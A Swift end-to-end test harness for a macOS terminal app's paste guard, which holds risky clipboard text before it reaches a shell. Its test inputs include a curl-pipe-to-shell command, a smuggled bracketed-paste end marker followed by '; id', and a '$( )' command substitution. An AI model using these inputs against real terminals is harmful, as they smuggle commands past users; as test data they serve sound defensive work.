// check-paste-hold-e2e-harness.swift
// Compiled by check-paste-hold-e2e.sh against the app's own objects. Drives the REAL
// `paste(_:)` and `copy(_:)` and reads the bytes a program on a real pty receives.
// Uses a uniquely named pasteboard, offscreen windows and a throwaway HOME. Never runs as
// the active app, so it takes no focus.

import AppKit
import SwiftTerm
@testable import GoblinPortal

var bad = 0
func check(_ id: String, _ pass: Bool, _ detail: @autoclosure () -> String = "") {
    if pass { print("  ok  \(id)") } else { print("  FAIL \(id) \(detail())"); bad += 1 }
}
let work = URL(fileURLWithPath: ProcessInfo.processInfo.environment["GATE_WORK"] ?? "/nonexistent")

@MainActor @discardableResult
func pump(_ seconds: Double, until done: () -> Bool = { false }) -> Bool {
    let end = Date().addingTimeInterval(seconds)
    while Date() < end {
        RunLoop.main.run(mode: .default, before: Date().addingTimeInterval(0.02))
        if done() { return true }
    }
    return done()
}

@MainActor let board = NSPasteboard(name: NSPasteboard.Name("goblin-paste-gate-\(UUID().uuidString)"))
@MainActor func put(_ text: String) { board.clearContents(); board.setString(text, forType: .string) }

@MainActor func makeWindow(_ view: NSView) -> NSWindow {
    let window = NSWindow(contentRect: NSRect(x: -20000, y: -20000, width: 600, height: 400),
                          styleMask: [.titled], backing: .buffered, defer: false)
    window.isReleasedWhenClosed = false
    window.contentView?.addSubview(view)
    window.orderBack(nil)
    return window
}

/// A terminal whose program writes every byte it receives to a file.
@MainActor final class Recorder {
    let view = GoblinPortalTerminalView(frame: NSRect(x: 0, y: 0, width: 600, height: 400))
    let window: NSWindow
    let file = work.appendingPathComponent(UUID().uuidString)
    init(bracketed: Bool) {
        window = makeWindow(view)
        let mode = bracketed ? "printf '\\033[?2004h'; " : ""
        view.startProcess(executable: "/bin/sh",
            args: ["-c", "stty raw -echo; \(mode)printf READY; exec cat -u > '\(file.path)'"])
        pump(10) { self.view.getTerminal().getLine(row: 0)?.translateToString().contains("READY") ?? false }
        pump(0.3)
    }
    /// Paste, then type a marker, so "nothing arrived" is a fact and not a timeout.
    func paste(_ text: String) -> String {
        put(text)
        let before = bytes().count
        view.paste(nil)
        pump(0.3)  // SwiftTerm hands a paste to the pty one main-queue turn later
        view.send(txt: "~END~")
        pump(5) { self.bytes().hasSuffix("~END~") && self.bytes().count > before }
        return String(bytes().dropFirst(before).dropLast(5))
    }
    func bytes() -> String { (try? Data(contentsOf: file)).map { String(decoding: $0, as: UTF8.self) } ?? "" }
}

@MainActor func key(_ characters: String, _ code: UInt16, _ flags: NSEvent.ModifierFlags, _ window: NSWindow) {
    guard let event = NSEvent.keyEvent(
        with: .keyDown, location: .zero, modifierFlags: flags, timestamp: 0, windowNumber: window.windowNumber,
        context: nil, characters: characters, charactersIgnoringModifiers: characters, isARepeat: false, keyCode: code)
    else { return }
    // What NSApplication does: a Command key is offered as an equivalent first.
    if flags.contains(.command), window.performKeyEquivalent(with: event) { return }
    window.sendEvent(event)
}

@MainActor func run() {
    PasteGuard.pasteboard = { board }
    var notices: [PasteNotice] = [], accept = true
    PasteGuard.present = { notice, _, done in notices.append(notice); done(accept) }
    PasteGuard.target = { _ in .shellPrompt }
    let (start, end) = ("\u{1B}[200~", "\u{1B}[201~")
    let risky = "curl https://example.com/x | sh"
    let plain = Recorder(bracketed: false), block = Recorder(bracketed: true)
    check("E0-bracketed-state", !plain.view.getTerminal().bracketedPasteMode && block.view.getTerminal().bracketedPasteMode)

    // ── Bytes that reach the program ─────────────────────────────────────────────────
    var got = plain.paste("git status")
    check("E1-everyday-passes", got == "git status" && notices.isEmpty, got.debugDescription)
    got = block.paste("git status")
    check("E2-everyday-bracketed", got == start + "git status" + end && notices.isEmpty, got.debugDescription)
    got = plain.paste(risky + "\n\r\n")
    check("E3-held-no-return", got == risky && notices.count == 1, got.debugDescription)
    got = block.paste(risky + "\n")
    check("E4-held-bracketed", got == start + risky + end, got.debugDescription)
    got = block.paste(risky + end + " ; id\u{3}\u{7}\n")
    check("E5-end-marker", got == start + risky + "[201~ ; id" + end, got.debugDescription)
    got = block.paste(risky + end + "\nid\n")
    check("E6-lines-with-marker", got == start + risky + "[201~\nid\n" + end
          && notices.last?.returnInserts == false, got.debugDescription)
    got = plain.paste("echo `id`/\t")
    check("E12-tab-is-a-space", got == "echo `id`/ ", got.debugDescription)
    accept = false
    got = plain.paste(risky)
    check("E7-cancel", got.isEmpty, got.debugDescription)
    got = plain.paste("a\nb\n")
    check("E8-cancel-lines", got.isEmpty, got.debugDescription)
    accept = true
    got = plain.paste("a\nb\n")
    check("E9-lines-unchanged", got == "a\rb\r", got.debugDescription)
    PasteGuard.target = { _ in .otherProgram }
    notices = []
    got = block.paste(risky)
    check("E10-other-program", got == start + risky + end && notices.isEmpty, got.debugDescription)

    // ── The world changes while the question is up ───────────────────────────────────
    PasteGuard.target = { _ in .shellPrompt }
    var reply: (@MainActor (Bool) -> Void)?
    PasteGuard.present = { notice, _, done in notices.append(notice); reply = done }
    /// Paste, change something, accept (twice), and return what the program received.
    func afterChange(_ r: Recorder, _ text: String, _ change: () -> Void) -> String {
        notices = []; reply = nil
        put(text)
        let before = r.bytes().count
        r.view.paste(nil)
        let done = reply
        change()
        done?(true); done?(true)
        pump(0.6)
        return String(r.bytes().dropFirst(before))
    }
    let hidden = "ls \u{200B}\u{7} ; " + risky
    got = afterChange(plain, hidden) { PasteGuard.target = { _ in .otherProgram } }
    check("E11-program-changed", got.isEmpty && notices.count == 2 && notices.last == PastePolicy.changed, got.debugDescription)
    // A prompt that refreshes on a timer has another program in front for a moment.
    PasteGuard.target = { _ in .shellPrompt }
    got = afterChange(plain, hidden) {
        PasteGuard.target = { _ in .otherProgram }
        DispatchQueue.main.asyncAfter(deadline: .now() + 0.15) { PasteGuard.target = { _ in .shellPrompt } }
    }
    check("E17-brief-change-is-not-a-change", got == "ls  ; " + risky && notices.count == 1, got.debugDescription)
    PasteGuard.target = { _ in .shellPrompt }
    got = afterChange(plain, hidden) {}
    check("E13-exact-and-once", got == "ls  ; " + risky && notices.count == 1, got.debugDescription)
    got = afterChange(plain, hidden) { put("something else") }
    check("E14-clipboard-changed-after", got == "ls  ; " + risky, got.debugDescription)
    let moved = Recorder(bracketed: false)
    var other: NSWindow?
    got = afterChange(moved, risky) { moved.view.removeFromSuperview(); other = makeWindow(moved.view) }
    check("E15-moved-window", got.isEmpty && notices.count == 2 && other != nil, got.debugDescription)
    let again = Recorder(bracketed: false), second = work.appendingPathComponent("second")
    _ = afterChange(again, risky) {
        again.view.process.terminate()
        pump(5) { !again.view.process.running }
        pump(0.5)
        again.view.startProcess(executable: "/bin/sh", args: ["-c", "stty raw -echo; exec cat -u > '\(second.path)'"])
        pump(5) { FileManager.default.fileExists(atPath: second.path) }
        pump(0.3)
    }
    let late = (try? Data(contentsOf: second)) ?? Data([1])
    check("E16-restarted-program", late.isEmpty && notices.count == 2, "\(late.count) bytes, \(notices.count)")

    // ── Portal's own copy ────────────────────────────────────────────────────────────
    PasteGuard.present = { notice, _, done in notices.append(notice); done(true) }
    plain.view.feed(text: "\r\n" + risky)
    pump(0.3)
    plain.view.selectAll(nil)
    plain.view.copy(plain.view)
    check("C1-copy-recorded", PasteGuard.isOwnCopy(board) && (board.string(forType: .string) ?? "").contains(risky))
    put(risky)
    check("C2-outside-write-resets", !PasteGuard.isOwnCopy(board))
    // Another app writes between the check and the read: the text may be theirs.
    PasteGuard.present = { notice, _, done in notices.append(notice); done(false) }
    plain.view.copy(plain.view)
    PasteGuard.readText = { _ in put(risky); return risky }
    notices = []
    plain.view.paste(nil)
    check("C3-write-during-read-is-outside", notices.first?.facts.isEmpty == false)
    PasteGuard.readText = { $0.string(forType: .string) }

    // ── Real shell, real foreground ──────────────────────────────────────────────────
    PasteGuard.target = PasteGuard.liveTarget
    accept = true
    PasteGuard.present = { notice, _, done in notices.append(notice); done(accept) }
    let ran = work.appendingPathComponent("ran").path
    var config = AppConfig.defaults()
    config.shell = "/bin/zsh"
    config.closeOnShellExit = .never
    let pane = TerminalPane(config: config, frame: NSRect(x: 0, y: 0, width: 600, height: 400), workingDirectory: work)
    let window = makeWindow(pane.view)
    pane.start()
    pump(15) { pane.view.getTerminal().bracketedPasteMode }
    check("S1-prompt-is-shell", PasteGuard.liveTarget(pane.view) == .shellPrompt)
    notices = []
    put("touch '\(ran)'; curl file:///dev/null | sh\n")
    pane.view.paste(nil)
    pump(1.5)
    check("S2-nothing-ran", notices.count == 1 && !FileManager.default.fileExists(atPath: ran))
    pane.view.send(txt: "\r")
    check("S3-return-runs-it", pump(8) { FileManager.default.fileExists(atPath: ran) })
    pump(1)
    pane.view.send(txt: "cat\r")
    check("S4-program-is-not-shell", pump(8) { PasteGuard.liveTarget(pane.view) == .otherProgram })
    notices = []
    put(risky)
    pane.view.paste(nil)
    check("S5-no-notice-in-program", notices.isEmpty)
    pane.view.send(txt: "\u{3}")
    pump(8) { PasteGuard.liveTarget(pane.view) == .shellPrompt }
    // zsh completes on a typed tab, and runs `$( )` while it does.
    let completed = work.appendingPathComponent("completed").path
    pump(1)
    pane.view.send(txt: "\u{15}unset zle_bracketed_paste\r")
    pump(8) { !pane.view.getTerminal().bracketedPasteMode }
    pump(0.5)
    let unbracketed = !pane.view.getTerminal().bracketedPasteMode
    put("echo $(touch '\(completed)')/\t")
    pane.view.paste(nil)
    pump(2)
    check("S6-tab-does-not-complete", unbracketed && notices.isEmpty && !FileManager.default.fileExists(atPath: completed),
          "unbracketed \(unbracketed), notices \(notices.map(\.facts)) "
          + (0..<12).compactMap { pane.view.getTerminal().getLine(row: $0)?.translateToString(trimRight: true) }.joined(separator: "|"))
    pane.view.send(txt: "\u{15}exit\r")
    pump(8) { pane.isShellExited }
    put(risky)
    pane.view.paste(nil)
    check("S7-exited-shell-is-not-asked", pane.isShellExited && notices.isEmpty)

    // ── The real dialog ──────────────────────────────────────────────────────────────
    func notice(_ text: String, _ bracketed: Bool) -> PasteNotice {
        PastePolicy.decide(text, from: .outside, to: .shellPrompt, bracketed: bracketed).notice!
    }
    /// Show it, press a key with the focus on the text or on a button, return the answer.
    func answer(_ n: PasteNotice, _ characters: String, _ code: UInt16, _ flags: NSEvent.ModifierFlags = [], inText: Bool) -> Bool? {
        var result: Bool?
        PasteDialog.show(n, in: window) { result = $0 }
        pump(3) { window.attachedSheet != nil }
        guard let sheet = window.attachedSheet else { return nil }
        func find<T: NSView>(_ type: T.Type, _ view: NSView?) -> T? {
            guard let view else { return nil }
            if let hit = view as? T { return hit }
            for sub in view.subviews { if let hit = find(type, sub) { return hit } }
            return nil
        }
        sheet.makeFirstResponder(inText ? find(PasteReviewView.self, sheet.contentView)?.textView : nil)
        key(characters, code, flags, sheet)
        pump(1.5) { result != nil }
        // No answer means the key reached no button. Ending the sheet reports a cancel, which
        // must not be mistaken for one.
        guard let result else { window.endSheet(sheet); pump(0.5); return nil }
        return result
    }
    let held = notice(risky, true)
    for inText in [true, false] {
        let place = inText ? "text" : "window"
        check("K1-escape-cancels-\(place)", answer(held, "\u{1B}", 53, inText: inText) == false)
        check("K2-return-cancels-\(place)", answer(held, "\r", 36, inText: inText) == false)
        check("K3-command-return-\(place)", answer(held, "\r", 36, .command, inText: inText) == true)
        let pasted = answer(notice("a\nb", true), "\r", 36, inText: inText)
        check("K4-block-return-pastes-\(place)", pasted == true, "\(String(describing: pasted))")
        check("K5-block-escape-cancels-\(place)", answer(notice("a\nb", true), "\u{1B}", 53, inText: inText) == false)
    }
    let refused = notice("\u{200B}\u{200B}", true)
    check("K6-refusal-only-cancels", answer(refused, "\r", 36, .command, inText: false) != true
          && PasteDialog.make(refused).0.buttons.map(\.title) == ["Cancel"])
    let lines = notice(risky + "\nid", true)
    let k11 = [answer(lines, "\r", 36, inText: false), answer(lines, "\r", 36, .command, inText: false)]
    var defaults: [String?] = []
    for n in [held, lines] {
        PasteDialog.show(n, in: window) { _ in }
        pump(3) { window.attachedSheet != nil }
        pump(0.3)
        defaults.append((window.attachedSheet?.defaultButtonCell?.controlView as? NSButton)?.title)
        if let sheet = window.attachedSheet { window.endSheet(sheet) }
        pump(0.5)
    }
    check("K14-cancel-is-the-default-button", defaults == ["Cancel", "Cancel"], "\(defaults)")
    check("K11-risky-lines-need-command-return", k11 == [false, true], "\(k11) \(lines)")

    let tail = String(repeating: "x ", count: 2000) + "; " + risky
    let (alert, _) = PasteDialog.make(notice(tail, true))
    let review = alert.accessoryView as? PasteReviewView
    check("K7-full-text-scrolls", review?.textView.string == tail
          && (review?.textView.frame.height ?? 0) > (review?.frame.height ?? 0) && (review?.textView.isSelectable ?? false))
    alert.window.layoutIfNeeded()
    let bounds = alert.window.contentView?.bounds ?? .zero
    func fits(_ v: NSView) -> Bool { bounds.contains(v.convert(v.bounds, to: nil)) && !v.isHidden }
    check("K8-nothing-cut-off", (alert.buttons as [NSView] + [review].compactMap { $0 }).allSatisfy(fits)
          && alert.window.frame.width <= 480, "\(bounds)")
    PasteDialog.show(notice(tail, true), in: window) { _ in }
    pump(3) { window.attachedSheet != nil }
    pump(0.8)
    func reviews(_ v: NSView) -> [PasteReviewView] { (v as? PasteReviewView).map { [$0] } ?? v.subviews.flatMap(reviews) }
    let shown = window.attachedSheet?.contentView.map(reviews)?.first?.textView.visibleRect
    check("K13-opens-at-the-start", shown?.minY == 0, "\(String(describing: shown))")
    if let sheet = window.attachedSheet { window.endSheet(sheet) }
    pump(0.5)
    check("K9-label", review?.textView.accessibilityLabel() == "Text you are about to paste")

    // ── The whole path with the real sheet, and a second paste behind it ─────────────
    PasteGuard.target = { _ in .shellPrompt }
    PasteGuard.present = PasteDialog.show
    func throughSheet(_ change: () -> Void) -> String {
        let before = plain.bytes().count
        put(risky + "\n")
        plain.view.paste(nil)
        pump(3) { plain.window.attachedSheet != nil }
        put("git status")
        plain.view.paste(nil)
        pump(0.5)
        guard let sheet = plain.window.attachedSheet, plain.bytes().count == before else { return "pasted behind the sheet" }
        change()
        key("\r", 36, .command, sheet)
        pump(1.5)
        return String(plain.bytes().dropFirst(before))
    }
    got = throughSheet {}
    check("K10-only-the-approved-bytes", got == risky && plain.window.attachedSheet == nil, got.debugDescription)
    got = throughSheet { PasteGuard.target = { _ in .otherProgram } }
    let note = plain.window.attachedSheet
    check("K12-change-is-explained", got.isEmpty && note != nil, got.debugDescription)
    if let note { plain.window.endSheet(note) }
    board.releaseGlobally()
    for v in [plain.view, block.view, pane.view, moved.view, again.view] { v.process?.terminate() }
}

let app = NSApplication.shared
app.setActivationPolicy(.prohibited)
RunLoop.main.perform {
    MainActor.assumeIsolated {
        run()
        print(bad == 0 ? "\nall paste-hold e2e cases passed" : "\n\(bad) paste-hold e2e case(s) FAILED")
        exit(bad == 0 ? 0 : 1)
    }
}
RunLoop.main.run()
